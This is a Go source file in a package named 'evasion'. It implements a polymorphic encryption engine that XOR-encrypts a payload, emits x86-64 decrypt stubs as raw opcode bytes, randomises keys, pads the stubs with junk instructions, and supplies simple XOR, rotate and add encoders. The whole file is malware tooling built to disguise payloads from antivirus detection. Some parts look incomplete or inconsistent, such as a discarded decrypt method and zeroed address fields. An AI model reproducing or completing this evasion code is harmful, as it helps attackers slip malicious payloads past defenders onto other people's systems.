package evasion

import (
	"crypto/rand"
	"encoding/hex"

	"math/big"
)

type PolymorphicEngine struct {
	Key         []byte
	DecryptStub []byte
	Encrypted   []byte
}

func NewPolymorphicEngine() *PolymorphicEngine {
	key := make([]byte, 16)
	rand.Read(key)

	return &PolymorphicEngine{
		Key: key,
	}
}

func (pe *PolymorphicEngine) EncryptPayload(payload []byte) ([]byte, error) {
	encrypted := make([]byte, len(payload))
	for i := range payload {
		encrypted[i] = payload[i] ^ pe.Key[i%len(pe.Key)]
	}
	pe.Encrypted = encrypted
	return encrypted, nil
}

func (pe *PolymorphicEngine) GenerateStub() []byte {
	stub := []byte{
		0x48, 0x31, 0xC0,
		0x48, 0x31, 0xDB,
		0x48, 0x31, 0xC9,
		0x48, 0x31, 0xD2,
		0x48, 0x31, 0xF6,
		0x48, 0x31, 0xFF,
		0xEB, 0x00,
	}

	stub = append(stub, pe.Key...)
	stub = append(stub, pe.Encrypted...)

	return stub
}

func (pe *PolymorphicEngine) Mutate() {
	newKey := make([]byte, 16)
	rand.Read(newKey)
	pe.Key = newKey

	decryptMethods := []string{
		"xor",
		"xor_chain",
		"add_sub",
		"rol_ror",
	}
	method := decryptMethods[randomInt(len(decryptMethods))]
	_ = method
}

func (pe *PolymorphicEngine) GenerateDecryptLoop(method string) []byte {
	switch method {
	case "xor":
		return pe.generateXorDecrypt()
	case "add_sub":
		return pe.generateAddSubDecrypt()
	case "rol_ror":
		return pe.generateRolRorDecrypt()
	default:
		return pe.generateXorDecrypt()
	}
}

func (pe *PolymorphicEngine) generateXorDecrypt() []byte {
	return []byte{
		0x48, 0x8D, 0x35,
		0x00, 0x00, 0x00, 0x00,
		0x48, 0x8D, 0x3D,
		0x00, 0x00, 0x00, 0x00,
		0xB9,
		0x00, 0x00, 0x00, 0x00,
		0xAC,
		0x30, 0x07,
		0x47,
		0xE2, 0xFA,
	}
}

func (pe *PolymorphicEngine) generateAddSubDecrypt() []byte {
	if len(pe.Encrypted) == 0 || len(pe.Key) == 0 {
		return pe.generateXorDecrypt()
	}
	stub := []byte{
		0x48, 0x31, 0xC0,
		0x48, 0x31, 0xDB,
		0x48, 0x31, 0xC9,
		0x48, 0x31, 0xD2,
	}
	stub = append(stub, 0xBE)
	stub = append(stub, byte(len(pe.Encrypted)))
	stub = append(stub, 0x00, 0x00, 0x00)
	stub = append(stub, 0xBF)
	stub = append(stub, 0x00, 0x00, 0x00, 0x00)
	stub = append(stub, 0xB9)
	stub = append(stub, byte(len(pe.Encrypted)))
	stub = append(stub, 0x00, 0x00, 0x00)
	stub = append(stub,
		0xAC,
		0x2C, pe.Key[0],
		0xAA,
		0x47,
		0xE2, 0xFA,
	)
	return stub
}

func (pe *PolymorphicEngine) generateRolRorDecrypt() []byte {
	if len(pe.Encrypted) == 0 || len(pe.Key) == 0 {
		return pe.generateXorDecrypt()
	}
	stub := []byte{
		0x48, 0x31, 0xC0,
		0x48, 0x31, 0xDB,
		0x48, 0x31, 0xC9,
		0x48, 0x31, 0xD2,
	}
	stub = append(stub, 0xBE)
	stub = append(stub, byte(len(pe.Encrypted)))
	stub = append(stub, 0x00, 0x00, 0x00)
	stub = append(stub, 0xBF)
	stub = append(stub, 0x00, 0x00, 0x00, 0x00)
	stub = append(stub, 0xB9)
	stub = append(stub, byte(len(pe.Encrypted)))
	stub = append(stub, 0x00, 0x00, 0x00)
	stub = append(stub,
		0xAC,
		0xD0, 0xC8,
		0xAA,
		0x47,
		0xE2, 0xFA,
	)
	return stub
}

func (pe *PolymorphicEngine) AddJunkInstructions(stub []byte) []byte {
	junkOps := [][]byte{
		{0x90},
		{0x48, 0x31, 0xC0},
		{0x48, 0x31, 0xDB},
		{0x48, 0x31, 0xC9},
		{0x48, 0x31, 0xD2},
		{0x48, 0x31, 0xF6},
		{0x48, 0x31, 0xFF},
		{0x48, 0x87, 0xDB},
		{0x48, 0x87, 0xC9},
		{0x48, 0x87, 0xD2},
	}

	var result []byte
	for _, b := range stub {
		result = append(result, b)
		if randomInt(4) == 0 {
			result = append(result, junkOps[randomInt(len(junkOps))]...)
		}
	}

	return result
}

func (pe *PolymorphicEngine) GetKeyHex() string {
	return hex.EncodeToString(pe.Key)
}

func randomInt(max int) int {
	n, err := rand.Int(rand.Reader, big.NewInt(int64(max)))
	if err != nil {
		return 0
	}
	return int(n.Int64())
}

type Encoder struct {
	Type   string
	Key    []byte
	Rounds int
}

func NewEncoder(encType string) *Encoder {
	return &Encoder{
		Type:   encType,
		Rounds: 1,
	}
}

func (e *Encoder) Encode(data []byte) []byte {
	switch e.Type {
	case "xor":
		return e.xorEncode(data)
	case "rol":
		return e.rolEncode(data)
	case "ror":
		return e.rorEncode(data)
	case "add":
		return e.addEncode(data)
	default:
		return e.xorEncode(data)
	}
}

func (e *Encoder) xorEncode(data []byte) []byte {
	if len(e.Key) == 0 {
		e.Key = make([]byte, 1)
		rand.Read(e.Key)
	}

	encoded := make([]byte, len(data))
	for i := range data {
		encoded[i] = data[i] ^ e.Key[i%len(e.Key)]
	}
	return encoded
}

func (e *Encoder) rolEncode(data []byte) []byte {
	encoded := make([]byte, len(data))
	for i := range data {
		encoded[i] = data[i]<<1 | data[i]>>7
	}
	return encoded
}

func (e *Encoder) rorEncode(data []byte) []byte {
	encoded := make([]byte, len(data))
	for i := range data {
		encoded[i] = data[i]>>1 | data[i]<<7
	}
	return encoded
}

func (e *Encoder) addEncode(data []byte) []byte {
	if len(e.Key) == 0 {
		e.Key = []byte{0x10}
	}

	encoded := make([]byte, len(data))
	for i := range data {
		encoded[i] = data[i] + e.Key[i%len(e.Key)]
	}
	return encoded
}


